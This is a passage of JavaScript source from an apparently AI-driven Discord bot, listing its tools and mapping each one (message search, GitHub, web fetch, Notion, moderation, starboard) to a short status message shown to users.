    action: str('show | set | disable'), channel: str('Starboard channel.'), threshold: { type: 'integer' }, emoji: str('Emoji (default ⭐).'),
  }, ['action']),
];

export const TOOLS = {
  deep_recall, search_messages, read_channel, list_channels, find_member, get_events, get_summaries,
  github_repos, github_read, github_search, web_search, fetch_url, read_doc, search_docs,
  post_message, create_reminder, list_reminders, cancel_reminder, save_note, notion_find, notion_edit, browser_task,
  ...ADMIN_TOOLS, ...ADMIN_PLUS_TOOLS, ...PUBLIC_PLUS_TOOLS, self_review,
};

export function toolStatus(name, args) {
  switch (name) {
    case 'deep_recall': return 'Reading the full server history...';
    case 'search_messages': return `Searching messages for "${truncate(args.query || '', 60)}"${args.channel ? ` in #${String(args.channel).replace(/^#/, '')}` : ''}...`;
    case 'read_channel': return `Reading ${args.channel === 'here' || !args.channel ? 'this channel' : `#${String(args.channel).replace(/^#/, '')}`}...`;
    case 'list_channels': return 'Checking which channels exist...';
    case 'find_member': return `Looking up ${truncate(args.name || 'someone', 40)}...`;
    case 'get_events': return 'Checking the server Events tab...';
    case 'get_summaries': return 'Pulling the daily summaries...';
    case 'github_repos': case 'github_read': case 'github_search': return `Looking at GitHub${args.repo ? ` (${args.repo})` : ''}...`;
    case 'web_search': return `Searching the web for "${truncate(args.query || '', 60)}"...`;
    case 'fetch_url': return `Opening ${truncate(args.url || '', 80)}...`;
    case 'create_reminder': return 'Scheduling it...';
    case 'server_info': case 'cleanup_report': return 'Looking over the server...';
    case 'manage_channel': return `Updating ${truncate(String(args.channel || args.name || 'the channel'), 40)}...`;
    case 'manage_thread': return 'Updating the thread...';
    case 'manage_role': return `Updating roles${args.role ? ` (${truncate(String(args.role), 30)})` : ''}...`;
    case 'moderate': return { warn: 'Logging a warning...', timeout: 'Timing them out...', ban: 'Swinging the hammer...', tempban: 'Swinging the hammer...', kick: 'Showing them the door...', purge: 'Cleaning up messages...' }[args.action] || 'Handling it...';
    case 'infractions': return 'Pulling the mod record...';
    case 'lockdown': return args.action === 'unlock' ? 'Lifting the lockdown...' : 'Locking it down...';
    case 'automod': return 'Configuring AutoMod...';
    case 'role_panel': return 'Building the role panel...';
    case 'logging': return 'Setting up logs...';
    case 'announce': return args.poll ? 'Posting the poll...' : 'Posting it...';
    case 'manage_event': return 'Updating events...';
    case 'manage_invite': return 'Handling invites...';
    case 'manage_emoji': return 'Handling emoji...';
    case 'giveaway': return 'Running the giveaway...';
    case 'tickets': return 'Setting up tickets...';
    case 'audit_log': return 'Reading the audit log...';
    case 'manage_server': return 'Updating server settings...';
    case 'starboard': return 'Setting up the starboard...';
    case 'member_info': return `Looking up ${truncate(String(args.member || 'them'), 40)}...`;
    case 'auto_roles': return 'Setting up auto-roles...';
    case 'admin_log': return 'Checking the admin log...';
    case 'confirm_admin_action': return 'Confirmed, doing it...';
    case 'self_review': return args.action === 'review' ? 'Reviewing my recent feedback...' : 'Checking what I\'ve learned...';
    case 'post_message': return `Posting in ${truncate(String(args.channel || 'here'), 50)}...`;
    case 'cancel_reminder': return 'Cancelling it...';
    case 'notion_find': return 'Checking Notion...';
    case 'browser_task': return 'Working in my browser...';
    case 'notion_edit': return { create: 'Adding it to Notion...', comment: 'Commenting in Notion...', append: 'Writing it into Notion...', undo: 'Undoing it in Notion...', history: 'Checking my Notion edits...' }[args.action] || 'Updating Notion...';
    default: return 'Working on it...';
  }
}
